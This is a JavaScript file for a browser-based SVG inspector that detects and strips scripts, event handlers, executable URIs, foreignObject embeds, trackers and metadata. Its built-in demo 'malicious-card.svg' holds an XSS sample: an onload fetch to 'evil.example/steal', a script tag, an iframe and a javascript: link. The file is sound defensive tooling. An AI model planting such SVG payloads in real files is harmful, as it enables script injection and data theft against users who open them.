(() => {
  'use strict';

  const $ = (id) => document.getElementById(id);

  const el = {
    drop: $('drop'),
    file: $('file'),
    msg: $('msg'),
    result: $('result'),
    preview: $('preview'),
    fname: $('fname'),
    finfo: $('finfo'),
    verdict: $('verdict'),
    finds: $('finds'),
    auditList: $('auditList'),
    metaList: $('metaList'),
    metaEmpty: $('metaEmpty'),
    cleanSize: $('cleanSize'),
    copyClean: $('copyClean'),
    cleanSource: $('cleanSource'),
    downloadClean: $('downloadClean'),
    another: $('another'),
  };

  const EXAMPLES = {
    clean: {
      name: 'shield-icon.svg',
      text: '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64" width="64" height="64"><path d="M32 6L10 15v16c0 14 9 24 22 27 13-3 22-13 22-27V15L32 6z" fill="none" stroke="#5FFFBF" stroke-width="4"/></svg>',
    },
    tracker: {
      name: 'invoice-badge.svg',
      text: '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 120 40" width="120" height="40"><!-- Exported by Illustrator 28.1 on workstation-04 --><metadata>Author: Alex Mercer; Project: Q4-Internal</metadata><rect width="120" height="40" rx="8" fill="#073642"/><text x="16" y="25" fill="#5FFFBF" font-family="monospace" font-size="14">VERIFIED</text><image href="https://track.analytics-beacon.example/svg-open?id=8821" width="1" height="1" opacity="0"/></svg>',
    },
    xss: {
      name: 'malicious-card.svg',
      text: '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100" onload="fetch(\'https://evil.example/steal\')"><rect width="100" height="100" fill="#002B36"/><script>alert("XSS")</script><foreignObject width="100" height="100"><body xmlns="http://www.w3.org/1999/xhtml"><iframe src="https://evil.example"></iframe></body></foreignObject><a href="javascript:alert(1)"><circle cx="50" cy="50" r="22" fill="#5FFFBF"/></a></svg>',
    },
  };

  let sanitizedSvg = '';
  let cleanName = 'clean.svg';
  let previewUrl = '';

  const copyText = async (text, btn) => {
    try {
      await navigator.clipboard.writeText(text);
    } catch {
      const ta = document.createElement('textarea');
      ta.value = text;
      ta.style.position = 'fixed';
      ta.style.opacity = '0';
      document.body.appendChild(ta);
      ta.select();
      document.execCommand('copy');
      ta.remove();
    }
    const orig = btn.textContent;
    btn.textContent = 'Copied';
    btn.classList.add('copied');
    setTimeout(() => {
      btn.textContent = orig;
      btn.classList.remove('copied');
    }, 1400);
  };

  const addFind = (level, title, detail) => {
    const li = document.createElement('li');
    li.className = `find ${level}`;
    const h3 = document.createElement('h3');
    h3.textContent = title;
    const p = document.createElement('p');
    p.textContent = detail;
    li.append(h3, p);
    el.finds.appendChild(li);
  };

  const addRow = (dl, label, value, cls = '') => {
    const row = document.createElement('div');
    row.className = cls ? `mrow ${cls}` : 'mrow';
    const dt = document.createElement('dt');
    dt.textContent = label;
    const dd = document.createElement('dd');
    dd.textContent = value;
    row.append(dt, dd);
    dl.appendChild(row);
  };

  const inspectSvg = (raw, fileName) => {
    const doc = new DOMParser().parseFromString(raw, 'image/svg+xml');
    const parseErr = doc.querySelector('parsererror');
    const root = doc.documentElement;
    if (parseErr || !root || root.nodeName.toLowerCase() !== 'svg') {
      el.msg.textContent = 'Could not parse this as a valid SVG file.';
      el.result.hidden = true;
      return;
    }

    el.msg.textContent = '';
    el.finds.textContent = '';
    el.auditList.textContent = '';
    el.metaList.textContent = '';
    if (previewUrl) { URL.revokeObjectURL(previewUrl); previewUrl = ''; }

    const scripts = [...doc.querySelectorAll('script')];
    const foreign = [...doc.querySelectorAll('foreignObject')];
    const metadataEls = [...doc.querySelectorAll('metadata')];
    const handlers = [];
    const badUris = [];
    const extUrls = [];
    const comments = [];

    // Walk all nodes for attributes, URLs, and XML comments
    const walk = (node) => {
      if (node.nodeType === 8) {
        const txt = (node.nodeValue || '').trim();
        if (txt) comments.push(txt);
      }
      if (node.nodeType === 1) {
        for (const attr of [...node.attributes]) {
          const name = attr.name.toLowerCase();
          const val = (attr.value || '').trim();
          if (name.startsWith('on')) {
            handlers.push(`${node.nodeName} ${attr.name}="${val.slice(0, 60)}"`);
          }
          if (/^(href|xlink:href|src|action|formaction)$/i.test(attr.name)) {
            if (/^(javascript|vbscript|data\s*:\s*text\/html):/i.test(val)) {
              badUris.push(`${node.nodeName} ${attr.name}="${val.slice(0, 60)}"`);
            } else if (/^(https?:)?\/\//i.test(val)) {
              extUrls.push(val);
            }
          }
          if (name === 'style') {
            const urlMatches = val.match(/url\(\s*['"]?(https?:)?\/\/[^)'"]+['"]?\s*\)/gi);
            if (urlMatches) extUrls.push(...urlMatches);
          }
        }
      }
      for (const child of [...node.childNodes]) walk(child);
    };
    walk(doc);

    // Check <style> blocks for external @import or url(http...)
    for (const st of [...doc.querySelectorAll('style')]) {
      const css = st.textContent || '';
      const urls = css.match(/(?:https?:)?\/\/[^\s)'";]+/gi);
      if (urls) extUrls.push(...urls);
    }

    // Build sanitized SVG clone
    const cleanDoc = doc.cloneNode(true);
    cleanDoc.querySelectorAll('script, foreignObject, metadata').forEach((n) => n.remove());
    const cleanWalk = (node) => {
      if (node.nodeType === 8) {
        node.parentNode && node.parentNode.removeChild(node);
        return;
      }
      if (node.nodeType === 1) {
        for (const attr of [...node.attributes]) {
          const name = attr.name.toLowerCase();
          const val = (attr.value || '').trim();
          if (name.startsWith('on')) {
            node.removeAttribute(attr.name);
          } else if (/^(href|xlink:href|src|action|formaction)$/i.test(attr.name)
            && (/^(javascript|vbscript|data\s*:\s*text\/html):/i.test(val) || /^(https?:)?\/\//i.test(val))) {
            node.removeAttribute(attr.name);
          } else if (name === 'style') {
            const cleanedStyle = val.replace(/url\(\s*['"]?(https?:)?\/\/[^)'"]+['"]?\s*\)/gi, 'none');
            node.setAttribute(attr.name, cleanedStyle);
          }
        }
      }
      for (const child of [...node.childNodes]) cleanWalk(child);
    };
    cleanWalk(cleanDoc);
    sanitizedSvg = new XMLSerializer().serializeToString(cleanDoc.documentElement);

    // Findings
    let danger = 0;
    let warn = 0;
    if (scripts.length > 0) {
      danger++;
      addFind('danger', `${scripts.length} <script> tag${scripts.length > 1 ? 's' : ''} found`, 'SVGs with scripts can run JavaScript if opened directly in a browser.');
    }
    if (handlers.length > 0) {
      danger++;
      addFind('danger', `${handlers.length} inline event handler${handlers.length > 1 ? 's' : ''}`, `Found ${handlers[0]}. Event handlers like onload= execute code automatically.`);
    }
    if (badUris.length > 0) {
      danger++;
      addFind('danger', `${badUris.length} executable URI${badUris.length > 1 ? 's' : ''}`, `Found ${badUris[0]}.`);
    }
    if (foreign.length > 0) {
      danger++;
      addFind('danger', `${foreign.length} <foreignObject> embed${foreign.length > 1 ? 's' : ''}`, 'foreignObject can embed arbitrary HTML or iframes inside an SVG.');
    }
    if (extUrls.length > 0) {
      warn++;
      addFind('warn', `${extUrls.length} external network URL${extUrls.length > 1 ? 's' : ''}`, `External links like ${extUrls[0]} can phone home and log your IP address when opened.`);
    }
    if (metadataEls.length > 0 || comments.length > 0) {
      warn++;
      addFind('warn', 'Embedded metadata or comments', `Found ${metadataEls.length} <metadata> block(s) and ${comments.length} XML comment(s) that may leak author or tool info.`);
    }
    if (danger === 0 && warn === 0) {
      addFind('ok', 'Clean SVG', 'No scripts, event handlers, foreignObjects, external tracking URLs, or metadata found.');
    }

    if (danger > 0) {
      el.verdict.className = 'banner alert';
      el.verdict.innerHTML = `<strong>Warning</strong> &mdash; ${danger} active-content threat${danger > 1 ? 's' : ''} found. Use the sanitized copy below.`;
    } else if (warn > 0) {
      el.verdict.className = 'banner notice';
      el.verdict.innerHTML = `<strong>Caution</strong> &mdash; ${warn} privacy or metadata item${warn > 1 ? 's' : ''} found.`;
    } else {
      el.verdict.className = 'banner';
      el.verdict.innerHTML = '<strong>Looks clean</strong> &mdash; no active threats or trackers found.';
    }

    el.fname.textContent = fileName;
    cleanName = fileName.replace(/\.svg$/i, '') + '-clean.svg';
    el.finfo.textContent = `${raw.length.toLocaleString('en-US')} chars → ${sanitizedSvg.length.toLocaleString('en-US')} chars sanitized`;

    // Safe static preview via <img>
    previewUrl = URL.createObjectURL(new Blob([sanitizedSvg], { type: 'image/svg+xml' }));
    el.preview.src = previewUrl;

    addRow(el.auditList, '<script> tags', String(scripts.length), scripts.length ? 'hot' : '');
    addRow(el.auditList, 'on* handlers', String(handlers.length), handlers.length ? 'hot' : '');
    addRow(el.auditList, 'Executable URIs', String(badUris.length), badUris.length ? 'hot' : '');
    addRow(el.auditList, 'foreignObject', String(foreign.length), foreign.length ? 'hot' : '');
    addRow(el.auditList, 'External URLs', String(extUrls.length), extUrls.length ? 'flag' : '');

    const metaItems = [
      ...metadataEls.map((m, i) => [`Metadata #${i + 1}`, (m.textContent || '').trim().slice(0, 180)]),
      ...comments.map((c, i) => [`Comment #${i + 1}`, c.slice(0, 180)]),
      ...extUrls.map((u, i) => [`External URL #${i + 1}`, u]),
    ];
    el.metaEmpty.hidden = metaItems.length > 0;
    for (const [k, v] of metaItems) addRow(el.metaList, k, v, 'flag');

    el.cleanSize.textContent = `${sanitizedSvg.length.toLocaleString('en-US')} bytes`;
    el.cleanSource.textContent = sanitizedSvg;
    el.result.hidden = false;
  };

  const handleFile = async (file) => {
    if (!file) return;
    const text = await file.text();
    inspectSvg(text, file.name || 'pasted.svg');
  };

  el.file.addEventListener('change', (e) => {
    const f = e.target.files && e.target.files[0];
    if (f) handleFile(f);
  });

  ['dragenter', 'dragover'].forEach((ev) => {
    el.drop.addEventListener(ev, (e) => { e.preventDefault(); el.drop.classList.add('over'); });
  });
  ['dragleave', 'drop'].forEach((ev) => {
    el.drop.addEventListener(ev, (e) => { e.preventDefault(); el.drop.classList.remove('over'); });
  });
  el.drop.addEventListener('drop', (e) => {
    const f = e.dataTransfer && e.dataTransfer.files && e.dataTransfer.files[0];
    if (f) handleFile(f);
  });

  document.addEventListener('paste', (e) => {
    const txt = e.clipboardData && e.clipboardData.getData('text/plain');
    if (txt && /<svg[\s>]/i.test(txt)) {
      e.preventDefault();
      inspectSvg(txt, 'pasted.svg');
    }
  });

  document.querySelectorAll('.chip[data-ex]').forEach((chip) => {
    chip.addEventListener('click', () => {
      const ex = EXAMPLES[chip.getAttribute('data-ex')];
      if (ex) inspectSvg(ex.text, ex.name);
    });
  });

  el.copyClean.addEventListener('click', (e) => {
    e.preventDefault();
    if (sanitizedSvg) copyText(sanitizedSvg, el.copyClean);
  });

  el.downloadClean.addEventListener('click', () => {
    if (!sanitizedSvg) return;
    const url = URL.createObjectURL(new Blob([sanitizedSvg], { type: 'image/svg+xml' }));
    const a = document.createElement('a');
    a.href = url;
    a.download = cleanName;
    a.click();
    setTimeout(() => URL.revokeObjectURL(url), 1500);
  });

  el.another.addEventListener('click', () => {
    sanitizedSvg = '';
    el.file.value = '';
    if (previewUrl) { URL.revokeObjectURL(previewUrl); previewUrl = ''; }
    el.result.hidden = true;
    el.msg.textContent = '';
    el.drop.focus();
  });
})();
